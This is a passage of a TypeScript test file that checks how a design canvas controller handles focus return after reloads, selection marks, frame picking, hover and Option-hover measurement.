          expect(h.doc.activeElement, which).toBe(holder);
          expect(button.focus, which).not.toHaveBeenCalled();
        } finally { h.controller.dispose(); }
      }
    });

    // The wait listens for focus moves only while it can still bring focus back.
    it("stops watching focus once the wait ends: focus came back, the selection was cleared, or the controller went", () => {
      const frames = [{ id: "intro", x: 0, y: 0, width: 10, height: 10, prototype: "390x844" }, { id: "hero", x: 0, y: 20, width: 10, height: 10 }];
      for (const end of ["found", "cleared", "disposed"] as const) {
        const { h, addButton } = setup();
        const added = vi.spyOn(h.host, "addEventListener"), removed = vi.spyOn(h.host, "removeEventListener");
        const watching = () => added.mock.calls.filter(call => call[0] === "focusin").length - removed.mock.calls.filter(call => call[0] === "focusin").length;
        try {
          h.select(1);
          h.doc.activeElement = addButton;
          h.controller.command("reload");
          expect(watching(), end).toBe(1);
          h.layout({ frames });
          if (end === "found") h.select(1);
          else if (end === "cleared") h.select(1, { target: null });
          else h.controller.dispose();
          expect(watching(), end).toBe(0);
        } finally { h.controller.dispose(); }
      }
    });

    it("brings focus back to the same button once a reload finds the selection again, unless it moved meanwhile", () => {
      for (const which of ["add", "play", "inspect"] as const) {
        const { h, add, addButton, inspect, inspectButton, holder, play, playButton } = setup();
        play.onFocusLost.mockImplementation(() => { h.doc.activeElement = holder; });
        try {
          const target = which === "play" ? frameTarget("intro") : h.target;
          h.select(1, { target });
          const button = which === "play" ? playButton()! : which === "inspect" ? inspectButton : addButton;
          h.doc.activeElement = button;
          h.controller.command("reload");
          expect((which === "play" ? play : which === "inspect" ? inspect : add).onFocusLost, which).toHaveBeenCalledOnce();
          expect(h.doc.activeElement, which).toBe(holder);
          h.layout({ frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10, prototype: "390x844" }, { id: "hero", x: 0, y: 20, width: 10, height: 10 }] });
          h.select(1, { target });
          expect(h.doc.activeElement, which).toBe(button);
          expect(inspect.restoreFocus).toHaveBeenCalledTimes(which === "inspect" ? 1 : 0);
          h.controller.command("reload");
          h.doc.activeElement = { name: "sidebar row" };
          h.layout({ frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10, prototype: "390x844" }, { id: "hero", x: 0, y: 20, width: 10, height: 10 }] });
          h.select(1, { target });
          expect(h.doc.activeElement, which).toEqual({ name: "sidebar row" });
        } finally { h.controller.dispose(); }
      }
    });
    // An agent's write reloads the canvas while the prototype window is in front, so these moves run with the window
    // behind; activation then restores the focus it had before, on a button that may be gone (POSTMORTEM 2026-11-17
    // 'Window activation put focus on Hide sidebar'), so each is made again on activation while the button still shows.
    describe("with the window in the background", () => {
      const frames = [{ id: "intro", x: 0, y: 0, width: 10, height: 10, prototype: "390x844" }, { id: "hero", x: 0, y: 20, width: 10, height: 10 }];
      const behind = (h: ReturnType<typeof selectionHarness>) => {
        vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout"] });
        Object.assign(h.doc, { hasFocus: () => false, querySelectorAll: () => [] });
        return () => { h.host.dispatchEvent(new Event("focus")); vi.runAllTimers(); };
      };
      afterEach(() => vi.useRealTimers());

      it("hands focus from a Play that went to Add to message again on activation", () => {
        const { h, addButton, playButton } = setup();
        try {
          h.select(1, { target: frameTarget("intro") });
          h.doc.activeElement = playButton();
          const activate = behind(h);
          h.select(2, { target: frameTarget("hero") });
          expect(addButton.focus).toHaveBeenCalledOnce();
          activate();
          expect(addButton.focus).toHaveBeenCalledTimes(3);
        } finally { h.controller.dispose(); }
      });

      it("brings focus back to the same button again on activation, unless the bubble went again", () => {
        for (const which of ["add", "play"] as const) {
          const { h, addButton, holder, play, playButton } = setup();
          play.onFocusLost.mockImplementation(() => { h.doc.activeElement = holder; });
          try {
            const target = which === "play" ? frameTarget("intro") : h.target;
            h.select(1, { target });
            const button = which === "play" ? playButton()! : addButton;
            h.doc.activeElement = button;
            const activate = behind(h);
            const returns = h.controller.bubbleReturns();
            h.controller.command("reload");
            h.layout({ frames });
            h.select(1, { target });
            expect(button.focus, which).toHaveBeenCalledOnce();
            // App's toolbar hand-off reads this to stand down.
            expect(h.controller.bubbleReturns(), which).toBe(returns + 1);
            activate();
            expect(button.focus, which).toHaveBeenCalledTimes(3);
            // Found again, then lost again before activation: the gone button is not focused.
            vi.mocked(button.focus).mockClear();
            h.controller.command("reload");
            h.layout({ frames });
            h.select(1, { target });
            expect(button.focus, which).toHaveBeenCalledOnce();
            h.receive({ type: "clear", seq: 2 });
            activate();
            expect(button.focus, which).toHaveBeenCalledOnce();
          } finally { h.controller.dispose(); vi.useRealTimers(); }
        }
      });

      it("ends a waiting hand-off once the bubble goes and App takes focus", () => {
        const { h, addButton, playButton } = setup();
        const live = new Set<unknown>();
        const add = h.host.addEventListener.bind(h.host), remove = h.host.removeEventListener.bind(h.host);
        vi.spyOn(h.host, "addEventListener").mockImplementation((type, listener, options) => { if (type === "focus") live.add(listener); add(type, listener, options); });
        vi.spyOn(h.host, "removeEventListener").mockImplementation((type, listener, options) => { if (type === "focus") live.delete(listener); remove(type, listener, options); });
        try {
          h.select(1, { target: frameTarget("intro") });
          h.doc.activeElement = playButton();
          behind(h);
          h.select(2, { target: frameTarget("hero") });
          expect(live.size).toBe(1);
          h.doc.activeElement = addButton;
          h.receive({ type: "clear", seq: 3 });
          expect(live.size).toBe(0);
        } finally { h.controller.dispose(); }
      });

      // Checked on the window's listeners: after dispose the bubble's marks are gone, so a left replay would focus nothing
      // and could not tell.
      it("drops a waiting hand-off when the controller goes", () => {
        const { h, playButton } = setup();
        const live = new Set<unknown>();
        const add = h.host.addEventListener.bind(h.host), remove = h.host.removeEventListener.bind(h.host);
        vi.spyOn(h.host, "addEventListener").mockImplementation((type, listener, options) => { if (type === "focus") live.add(listener); add(type, listener, options); });
        vi.spyOn(h.host, "removeEventListener").mockImplementation((type, listener, options) => { if (type === "focus") live.delete(listener); remove(type, listener, options); });
        const waiting = () => live.size;
        h.select(1, { target: frameTarget("intro") });
        h.doc.activeElement = playButton();
        behind(h);
        h.select(2, { target: frameTarget("hero") });
        expect(waiting()).toBe(1);
        // Focus off the bubble, so no hand-off to App ends the wait first.
        h.doc.activeElement = null;
        h.controller.dispose();
        expect(waiting()).toBe(0);
      });
    });
  });

  it("redraws the selection mark on a plain wheel pan without notifying React", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      expect(h.markOf("selected")?.style).toMatchObject({ left: "110px", top: "100px", width: "60px", height: "18px" });
      h.changed.mockClear();
      h.controller.wheel({ dx: 10, dy: 20, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
      expect(h.markOf("selected")?.style).toMatchObject({ left: "100px", top: "80px" });
      expect(h.changed).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  // A pan step moves the marks; their class, label text and roles stay as they were and are not written again.
  it("a wheel pan writes no unchanged class, label text or role on the marks", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.wheel({ dx: 10, dy: 20, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
      const writes: string[] = [];
      for (const mark of h.marks) {
        for (const key of ["className", "textContent"] as const) {
          let value = mark[key];
          Object.defineProperty(mark, key, { configurable: true, get: () => value, set: (next: string) => { writes.push(`${key}=${next}`); value = next; } });
        }
        Object.assign(mark, { setAttribute: (name: string) => writes.push(`set ${name}`), removeAttribute: (name: string) => writes.push(`remove ${name}`) });
      }
      for (let step = 0; step < 3; step++) h.controller.wheel({ dx: 10, dy: 20, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
      expect(h.markOf("selected")?.style).toMatchObject({ left: "70px", top: "20px" });
      expect(writes).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  it("takes a select from the open canvas into state, main and the size label inside the mark", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      const { rect: _rect, ...view } = h.target;
      expect(h.state().selection).toEqual(view);
      expect(h.send).toHaveBeenLastCalledWith([{ root: "/repo", canvas: { path: ".doan/canvases/a.html", id: "a" }, frame: { id: "hero" }, element: h.target.element }]);
      expect(h.markOf("dims")?.children.find(child => child.className === "")?.textContent).toBe("60 × 18");
      expect(h.markOf("selected")?.children).toEqual([h.markOf("dims")]);
      expect(h.overlay.append).toHaveBeenCalledWith(h.markOf("hover"), h.markOf("selected"));
      expect(h.markOf("selected")?.hidden).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("tells main once per selection, not on every layout", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.layout({ seq: 1, selectedRects: [{ x: 0, y: 0, width: 5, height: 5 }] });
      h.layout({ seq: 1, selectedRects: [{ x: 0, y: 3, width: 5, height: 5 }] });
      expect(h.send).toHaveBeenCalledTimes(1);
      expect(h.markOf("selected")?.style).toMatchObject({ top: "83px", width: "5px" });
    } finally { h.controller.dispose(); }
  });

  it("Esc steps back with a new seq, the outermost step clears, and a select sent before it is dropped", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.key("Escape");
      expect(h.current().contentWindow.postMessage).toHaveBeenLastCalledWith({ type: "select-parent", seq: 2 }, "*");
      stepAnswer(h);
      expect(h.state().selection).toBeNull();
      expect(h.send).toHaveBeenLastCalledWith([]);
      h.select(1);
      h.layout({ seq: 1, selectedRects: [h.target.rect] });
      expect(h.state().selection).toBeNull();
      expect(h.markOf("selected")?.hidden).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("a key message from the canvas steps like the app's own Esc", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.receive({ type: "key", seq: 0, key: "Escape" });
      stepAnswer(h);
      expect(h.state().selection).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("a clear from a click on the empty canvas clears without a notice", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.receive({ type: "clear", seq: 2 });
      expect(h.state()).toMatchObject({ selection: null, notice: "" });
      expect(h.send).toHaveBeenLastCalledWith([]);
    } finally { h.controller.dispose(); }
  });

  it("a null answer or a lost element clears with the notice until the next selection", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.select(1, { target: null });
      expect(h.state()).toMatchObject({ selection: null, notice: SELECTION_LOST });
      h.select(2);
      expect(h.state().notice).toBe("");
      h.layout({ seq: 2, selectedRects: [] });
      expect(h.state()).toMatchObject({ selection: null, notice: SELECTION_LOST });
    } finally { h.controller.dispose(); }
  });

  it("a reload keeps the selection, hides the mark and asks the new document for the same anchor", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      const old = h.current();
      h.controller.command("reload");
      expect(h.current()).not.toBe(old);
      expect(h.markOf("selected")?.hidden).toBe(true);
      expect(h.state().selection).not.toBeNull();
      h.select(1, {}, );
      expect(h.current().contentWindow.postMessage).not.toHaveBeenCalledWith(expect.objectContaining({ type: "select-anchor" }), "*");
      h.layout();
      expect(h.current().contentWindow.postMessage).toHaveBeenCalledWith({ type: "select-anchor", seq: 1, anchors: [{ doanId: "cta", selector: '[data-doan-id="cta"]' }] }, "*");
      h.select(1, { target: { ...h.target, rect: { x: 0, y: 0, width: 1, height: 1 } } });
      expect(h.markOf("selected")).toMatchObject({ hidden: false, style: { width: "1px" } });
      expect(h.send).toHaveBeenCalledTimes(1);
    } finally { h.controller.dispose(); }
  });

  it("opening another canvas clears the selection and tells main", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.openCanvas("/repo", h.other);
      expect(h.state().selection).toBeNull();
      expect(h.send).toHaveBeenLastCalledWith([]);
    } finally { h.controller.dispose(); }
  });

  it("a link to another document clears the selection", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.layout({ href: h.other.url });
      expect(h.state().selection).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("Select asks the canvas to pick that frame by index and id", () => {
    const h = selectionHarness();
    try {
      h.controller.selectFrame(1, "hero");
      const posted = h.current().contentWindow.postMessage.mock.calls.map((call) => call[0]);
      expect(posted.slice(-2)).toEqual([{ type: "measure" }, { type: "pick-frame", seq: 1, index: 1, id: "hero" }]);
    } finally { h.controller.dispose(); }
  });

  // The layout may have changed since the drawer row was drawn
  // (POSTMORTEM 2026-10-25 'Navigation feedback read the previous React snapshot').
  describe("a frame picked from the drawer", () => {
    const frame = (id: string, y: number) => ({ id, x: 0, y, width: 10, height: 10 });
    const picks = (h: ReturnType<typeof selectionHarness>) => h.current().contentWindow.postMessage.mock.calls.map(call => call[0]).filter(message => message.type === "pick-frame" || message.type === "measure");

    it("selects the row's frame by id after a reload reordered the frames", () => {
      const h = selectionHarness();
      try {
        h.layout({ frames: [frame("hero", 20), frame("intro", 0)] });
        h.current().contentWindow.postMessage.mockClear();
        h.controller.selectFrame(1, "hero");
        expect(picks(h)).toEqual([{ type: "measure" }, { type: "pick-frame", seq: 1, index: 0, id: "hero" }]);
      } finally { h.controller.dispose(); }
    });

    it("jumps to the frame the id resolved to", () => {
      const h = selectionHarness();
      try {
        h.layout({ frames: [frame("hero", 2000), frame("intro", 0)] });
        h.controller.selectFrame(1, "hero");
        h.layout({ frames: [frame("hero", 2000), frame("intro", 0)] });
        expect(h.state().currentFrame).toBe(0);
      } finally { h.controller.dispose(); }
    });

    // A loading iframe cannot hear the selection channel either: a command sent then would only move the app's seq
    // past the new document's first clicks.
    it("waits for the reloaded document's first layout, then picks the frame by id", () => {
      const h = selectionHarness();
      try {
        h.layout({ document: "doc", frames: [frame("intro", 0), frame("hero", 20)] });
        h.controller.command("reload");
        h.controller.selectFrame(1, "hero");
        expect(picks(h).filter(m => m.type === "pick-frame")).toEqual([]);
        h.layout({ document: "doc2", frames: [frame("hero", 20), frame("intro", 0)] });
        expect(picks(h).filter(m => m.type === "pick-frame")).toEqual([{ type: "pick-frame", seq: 1, index: 0, id: "hero" }]);
        h.select(1, { target: { rect: { x: 0, y: 20, width: 10, height: 10 }, tag: "section", frame: { id: "hero" }, frameIndex: 0, path: [{ label: "hero", selector: '[data-doan-frame="hero"]' }] } });
        expect(h.state().selection?.frame?.id).toBe("hero");
      } finally { h.controller.dispose(); }
    });

    it("Esc while it loads cancels the waiting pick", () => {
      const h = selectionHarness();
      try {
        h.layout({ document: "doc", frames: [frame("intro", 0), frame("hero", 20)] });
        h.controller.command("reload");
        h.controller.selectFrame(1, "hero");
        h.key("Escape");
        h.layout({ document: "doc2", frames: [frame("intro", 0), frame("hero", 20)] });
        expect(picks(h).filter(m => m.type === "pick-frame")).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    it("a frame gone from the reloaded document is not picked", () => {
      const h = selectionHarness();
      try {
        h.layout({ document: "doc", frames: [frame("intro", 0), frame("hero", 20)] });
        h.controller.command("reload");
        h.controller.selectFrame(1, "hero");
        h.layout({ document: "doc2", frames: [frame("intro", 0)] });
        expect(picks(h).filter(m => m.type === "pick-frame")).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    it("does nothing when the picked id is gone", () => {
      const h = selectionHarness();
      try {
        h.layout({ frames: [frame("intro", 0)] });
        h.current().contentWindow.postMessage.mockClear();
        h.controller.selectFrame(1, "hero");
        expect(picks(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    it("keeps the row's index when it still holds a repeated id, else takes the id's first frame", () => {
      const h = selectionHarness();
      try {
        h.layout({ frames: [frame("intro", 0), frame("dup", 20), frame("dup", 40)] });
        h.current().contentWindow.postMessage.mockClear();
        h.controller.selectFrame(2, "dup");
        expect(picks(h).at(-1)).toEqual({ type: "pick-frame", seq: 1, index: 2, id: "dup" });
        h.layout({ frames: [frame("dup", 0), frame("intro", 20)] });
        h.controller.selectFrame(2, "dup");
        expect(picks(h).at(-1)).toEqual({ type: "pick-frame", seq: 2, index: 0, id: "dup" });
      } finally { h.controller.dispose(); }
    });

    it("does nothing on an unlisted page", () => {
      const h = selectionHarness();
      try {
        h.layout({ href: "http://localhost/elsewhere.html" });
        h.current().contentWindow.postMessage.mockClear();
        h.controller.selectFrame(1, "hero");
        expect(picks(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });
  });

  it("clears hover on app pointer movement outside the iframe without notifying React", () => {
    const h = selectionHarness();
    try {
      h.receive({ type: "hover", seq: 0, rect: { x: 0, y: 0, width: 4, height: 4 } });
      h.changed.mockClear();
      h.host.dispatchEvent(new Event("pointermove"));
      expect(h.markOf("hover")?.hidden).toBe(true);
      expect(h.current().contentWindow.postMessage).toHaveBeenLastCalledWith({ type: "hover-leave", seq: 1 }, "*");
      h.receive({ type: "hover", seq: 0, rect: { x: 0, y: 0, width: 4, height: 4 } });
      expect(h.markOf("hover")?.hidden).toBe(true);
      expect(h.changed).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  it("restores the cached hover after Alt keyup without another canvas message", () => {
    const h = selectionHarness();
    try {
      h.receive({ type: "hover", seq: 0, rect: { x: 0, y: 0, width: 4, height: 4 } });
      h.changed.mockClear();
      h.key("Alt");
      expect(h.markOf("hover")?.hidden).toBe(true);
      h.host.dispatchEvent(Object.assign(new Event("keyup"), { key: "Alt" }));
      expect(h.markOf("hover")?.hidden).toBe(false);
      h.key("Alt");
      h.receive({ type: "hover", seq: 0, rect: { x: 0, y: 0, width: 4, height: 4 } });
      expect(h.markOf("hover")?.hidden).toBe(true);
      h.host.dispatchEvent(Object.assign(new Event("keyup"), { key: "Alt" }));
      expect(h.markOf("hover")?.hidden).toBe(false);
      expect(h.changed).not.toHaveBeenCalled();
      h.key("Alt");
      h.host.dispatchEvent(new Event("pointermove"));
      h.host.dispatchEvent(Object.assign(new Event("keyup"), { key: "Alt" }));
      expect(h.markOf("hover")?.hidden).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("takes Alt release from the canvas without reviving stale hover or clearing selection", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.receive({ type: "hover", seq: 0, rect: { x: 0, y: 0, width: 4, height: 4 } });
      h.changed.mockClear();
      // With a selection, ⌥ measures to the hover target: the stale release must not end that measurement.
      const measuring = () => h.markOf("hover")?.hidden === false && h.markOf("hover")?.className.split(" ").includes("measuring");
      h.key("Alt");
      expect(h.current().contentWindow.postMessage).toHaveBeenLastCalledWith({ type: "hover-alt", alt: true, seq: 1 }, "*");
      h.receive({ type: "key", key: "Alt", alt: false, seq: 0 });
      h.receive({ type: "hover", seq: 0, rect: { x: 0, y: 0, width: 4, height: 4 } });
      expect(measuring()).toBe(true);
      h.receive({ type: "hover", seq: 1, rect: { x: 0, y: 0, width: 4, height: 4 } });
      expect(measuring()).toBe(true);
      h.receive({ type: "key", key: "Alt", alt: false, seq: 1 });
      h.receive({ type: "hover", seq: 1, rect: { x: 0, y: 0, width: 4, height: 4 } });
      expect(h.markOf("hover")?.hidden).toBe(false);
      expect(measuring()).toBe(false);
      h.layout({ seq: 1, selectedRects: [{ x: 20, y: 30, width: 60, height: 18 }] });
      expect(h.markOf("selected")?.style.left).toBe("120px");
      expect(h.send).toHaveBeenCalledTimes(1);
      expect(h.changed).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  it("clears selection on a board margin click, but not on pan, zoom or modified clicks", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      for (const ctrl of [false, true]) {
        h.controller.wheel({ dx: 0, dy: 5, ctrl, meta: false, deltaMode: 0 }, { x: 0, y: 0 });
        expect(h.state()?.selection).not.toBeNull();
      }
      for (const fields of [{ altKey: true }, { ctrlKey: true }, { button: 2 }]) {
        h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0, ...fields }));
        expect(h.state()?.selection).not.toBeNull();
      }
      const controlClick = Object.assign(new Event("click"), { button: 0 });
      Object.defineProperty(controlClick, "target", { value: new EventTarget() });
      h.viewport.dispatchEvent(controlClick);
      expect(h.state()?.selection).not.toBeNull();
      h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0 }));
      expect(h.state()?.selection).toBeNull();
      expect(h.send).toHaveBeenLastCalledWith([]);
      expect(h.current().contentWindow.postMessage).toHaveBeenLastCalledWith({ type: "clear", seq: 2 }, "*");
      h.select(1);
      expect(h.state()?.selection).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("draws the hover mark and hides it on Alt or a wheel", () => {
    const h = selectionHarness();
    try {
      h.receive({ type: "hover", seq: 0, rect: { x: 0, y: 0, width: 4, height: 4 } });
      expect(h.markOf("hover")).toMatchObject({ hidden: false, style: { left: "100px", top: "80px", width: "4px" } });
      h.key("Alt");
      expect(h.markOf("hover")?.hidden).toBe(true);
      h.receive({ type: "hover", seq: 0, rect: { x: 0, y: 0, width: 4, height: 4 } });
      h.controller.wheel({ dx: 0, dy: 5, ctrl: false, meta: false, deltaMode: 0 }, { x: 0, y: 0 });
      expect(h.markOf("hover")?.hidden).toBe(true);
    } finally { h.controller.dispose(); }
  });
});

// PRODUCT §5 item 4. Which lines a pair of rects gives is measure.test.ts; these pin when the
// controller draws them and that measuring never touches the selection.
describe("Option-hover measurement", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });
  type H = ReturnType<typeof selectionHarness>;
  // 30 canvas px right of the harness's selection (10, 20, 60 × 18), on the same rows.
  const TARGET = { x: 100, y: 20, width: 40, height: 18 };
  const harness = () => { const h = selectionHarness(); h.layout({ document: "doc" }); return h; };
  const posted = (h: H) => h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>);
  // The canvas answers a hover command at that command's seq; a hover at the newest one is current.
  const hoverSeq = (h: H) => Math.max(0, ...posted(h).filter(m => typeof m.type === "string" && m.type.startsWith("hover-")).map(m => m.seq as number));
  const hover = (h: H, rect: Record<string, number> | null = TARGET) => h.receive({ type: "hover", seq: hoverSeq(h), rect });
  const container = (h: H) => h.marks.find(mark => mark.className.split(" ").includes("measure"));
  const lines = (h: H) => { const shown = container(h); return shown === undefined || shown.hidden ? [] : shown.children.filter(line => !line.hidden); };
  const labels = (h: H) => lines(h).filter(line => !line.className.split(" ").includes("dashed")).map(line => line.children[0]?.textContent).sort();
  const measuring = (h: H) => labels(h).length > 0;
  const outlined = (h: H, kind: "hover" | "selected") => h.markOf(kind)?.className.split(" ").includes("measuring") ?? false;
  const altUp = (h: H) => h.host.dispatchEvent(Object.assign(new Event("keyup"), { key: "Alt" }));
  const start = (h: H) => { h.select(1); h.key("Alt"); hover(h); expect(labels(h)).toEqual(["30"]); };

  it("measures from the selection to the hovered target while Option is held, without touching the selection", () => {
    const h = harness();
    try {
      start(h);
      const commands = posted(h).length;
      // The selection's right edge (70) to the target's left edge (100), on the selection's centre row (29); the
      // board sits at (100, 80) at 100 %.
      expect(lines(h)).toHaveLength(1);
      expect(lines(h)[0]!.style).toMatchObject({ left: "170px", top: "109px", width: "30px" });
      expect(h.markOf("hover")?.hidden).toBe(false);
      expect(outlined(h, "hover")).toBe(true);
      expect(outlined(h, "selected")).toBe(true);
      expect(h.markOf("dims")?.children[0]?.textContent).toBe("60 × 18");
      expect(h.state().selection).toMatchObject({ tag: "span" });
      expect(h.send).toHaveBeenCalledTimes(1);
      hover(h, { x: 10, y: 60, width: 60, height: 10 });
      expect(labels(h)).toEqual(["22"]);
      expect(posted(h).slice(commands).filter(m => !String(m.type).startsWith("hover-"))).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  it("draws the measurement above the size bubble", () => {
    const h = harness();
    try {
      start(h);
      const appended = h.overlay.append.mock.calls.flat();
      expect(appended.indexOf(container(h))).toBeGreaterThan(appended.indexOf(h.markOf("selected")));
    } finally { h.controller.dispose(); }
  });

  it("measures as soon as Option goes down over a resting pointer, and stops on Option's release in the app", () => {
    const h = harness();
    try {
      h.select(1);
      hover(h);
      expect(measuring(h)).toBe(false);
      h.key("Alt");
      expect(labels(h)).toEqual(["30"]);
      altUp(h);
      expect(measuring(h)).toBe(false);
      expect(h.markOf("hover")?.hidden).toBe(false);
      expect(outlined(h, "hover")).toBe(false);
      expect(outlined(h, "selected")).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("stops on Option's release in the canvas, and not on a release sent before the app's press", () => {
    const h = harness();
    try {
      start(h);
      h.receive({ type: "key", key: "Alt", alt: false, seq: hoverSeq(h) - 1 });
      expect(measuring(h)).toBe(true);
      h.receive({ type: "key", key: "Alt", alt: false, seq: hoverSeq(h) });
      expect(measuring(h)).toBe(false);
      expect(h.markOf("hover")?.hidden).toBe(false);
    } finally { h.controller.dispose(); }
  });

  // ⌘Tab to another app: the release happens there and never comes back as a keyup.
  it("stops when the app loses focus, and tells the canvas Option is up", () => {
    const h = harness();
    try {
      start(h);
      (h.doc as { hasFocus: () => boolean }).hasFocus = () => false;
      h.host.dispatchEvent(new Event("blur"));
      expect(measuring(h)).toBe(false);
      expect(posted(h).at(-1)).toEqual({ type: "hover-alt", alt: false, seq: hoverSeq(h) });
      hover(h);
      expect(measuring(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it.each<[string, (h: H) => void]>([
    ["Esc steps out of the selection", h => { h.key("Escape"); stepAnswer(h); }],
    ["another canvas opens", h => h.controller.openCanvas("/repo", h.other)],
  ])("stops when the selection goes while Option is held: %s", (_name, act) => {
    const h = harness();
    try {
      start(h);
      act(h);
      expect(h.state().selection).toBeNull();
      expect(measuring(h)).toBe(false);
      hover(h);
      expect(measuring(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("draws nothing while a reload looks for the selection again, nor after it fails to find it", () => {
    const h = harness();
    try {
      start(h);
      h.controller.command("reload");
      expect(measuring(h)).toBe(false);
      h.layout({ document: "doc2" });
      h.key("Alt");
      hover(h);
      expect(measuring(h)).toBe(false);
      h.receive({ type: "select", seq: 1, answer: "select-anchor", targets: [] });
      expect(h.state().selection).toBeNull();
      hover(h);
      expect(measuring(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("comes back once a reload finds the selection again", () => {
    const h = harness();
    try {
      start(h);
      h.controller.command("reload");
      h.layout({ document: "doc2" });
      h.select(1, { answer: "select-anchor" });
      hover(h);
      expect(labels(h)).toEqual(["30"]);
    } finally { h.controller.dispose(); }
  });

  it.each<[string, (h: H) => void]>([
    ["the canvas reports no target", h => hover(h, null)],
    ["the pointer leaves the canvas for the app", h => h.host.dispatchEvent(Object.assign(new Event("pointermove"), { altKey: true }))],
    ["the pointer moves on the app without Option", h => h.host.dispatchEvent(Object.assign(new Event("pointermove"), { altKey: false }))],
  ])("stops when the target goes: %s", (_name, act) => {
    const h = harness();
    try {
      start(h);
      act(h);
      expect(measuring(h)).toBe(false);
      expect(h.state().selection).toMatchObject({ tag: "span" });
    } finally { h.controller.dispose(); }
  });

  // Wherever the hover mark cannot show, no measurement shows either; one coming back needs the hover again.
  const press = (h: H, code: string) => h.host.dispatchEvent(Object.assign(new Event("keydown", { cancelable: true }), { code, key: code === "Space" ? " " : code.slice(3).toLowerCase() }));
  it.each<[string, (h: H) => unknown]>([
    ["picking", h => h.controller.pick()],
    ["the Hand tool", h => h.controller.setTool("hand")],
    ["Capture area", h => h.controller.startCapture()],
    ["a held Space", h => press(h, "Space")],
    ["a text drag", h => h.receive({ type: "text-range", document: "doc", epoch: 0, dragging: true, rects: [{ x: 10, y: 20, width: 50, height: 18 }] })],
    ["a problem overlay over the canvas", h => h.controller.setCovered(true)],
    ["a menu or dialog over the canvas", h => { (h.doc as { querySelector: () => unknown }).querySelector = () => ({}); }],
  ])("draws nothing during %s", async (_name, act) => {
    const h = harness();
    try {
      start(h);
      act(h);
      for (let i = 0; i < 6; i++) await Promise.resolve();
      if (!h.markOf("selected")?.hidden) h.key("Alt");
      hover(h);
      expect(measuring(h)).toBe(false);
      expect(outlined(h, "selected")).toBe(false);
    } finally { h.controller.dispose(); }
  });

  // A dialog, menu or problem overlay comes and goes over a resting pointer: the hover target is still there,
  // so the measurement hides and returns without another move.
  const covering = (h: H, open: boolean) => { (h.doc as { querySelector: () => unknown }).querySelector = () => (open ? {} : null); };
  it.each<[string, (h: H, open: boolean) => void]>([
    ["a modal leaving the canvas page", (h, open) => { covering(h, open); h.controller.setCanvasPage(!open); }],
    ["a problem's overlay", (h, open) => h.controller.setCovered(open)],
    ["a menu taking focus", (h, open) => { covering(h, open); h.host.dispatchEvent(new Event("focus")); }],
  ])("hides and brings back the measurement with the pointer still around %s", (_name, act) => {
    const h = harness();
    try {
      h.controller.setCanvasPage(true);
      start(h);
      act(h, true);
      expect(measuring(h)).toBe(false);
      act(h, false);
      expect(labels(h)).toEqual(["30"]);
    } finally { h.controller.dispose(); }
  });

  // The canvas reports a hover only on a pointer move. Where the hover could show again with the pointer resting on the
  // canvas, the app asks for the target under main's cursor point, in canvas px, on the hover channel.
  describe("hover under a resting pointer", () => {
    const flush = async () => { for (let i = 0; i < 6; i++) await Promise.resolve(); };
    const hoverAts = (h: H) => posted(h).filter(m => m.type === "hover-at");
    // The cursor (400, 300) over the iframe; the board sits at (100, 80) at 100 %, so the canvas point is (300, 220).
    const overCanvas = (h: H) => { (h.doc as { elementFromPoint?: () => unknown }).elementFromPoint = () => h.current(); };

    it("asks once a reload has a new document, and measures again when the selection is found", async () => {
      const h = harness();
      try {
        overCanvas(h);
        start(h);
        h.controller.command("reload");
        h.layout({ document: "doc2" });
        await flush();
        expect(hoverAts(h)).toEqual([{ type: "hover-at", x: 300, y: 220, seq: hoverSeq(h) }]);
        expect(posted(h).filter(m => m.type === "select-anchor").map(m => m.seq)).toEqual([1]);
        h.key("Alt");
        h.select(1, { answer: "select-anchor" });
        hover(h);
        expect(labels(h)).toEqual(["30"]);
      } finally { h.controller.dispose(); }
    });

    it.each<[string, (h: H, off: boolean) => void]>([
      ["a problem's overlay goes", (h, off) => h.controller.setCovered(!off)],
      ["the canvas page comes back after a modal", (h, off) => h.controller.setCanvasPage(off)],
    ])("asks when %s", async (_name, act) => {
      const h = harness();
      try {
        overCanvas(h);
        h.controller.setCanvasPage(true);
        start(h);
        act(h, false);
        // Under it the app's own pointer move took the hover away.
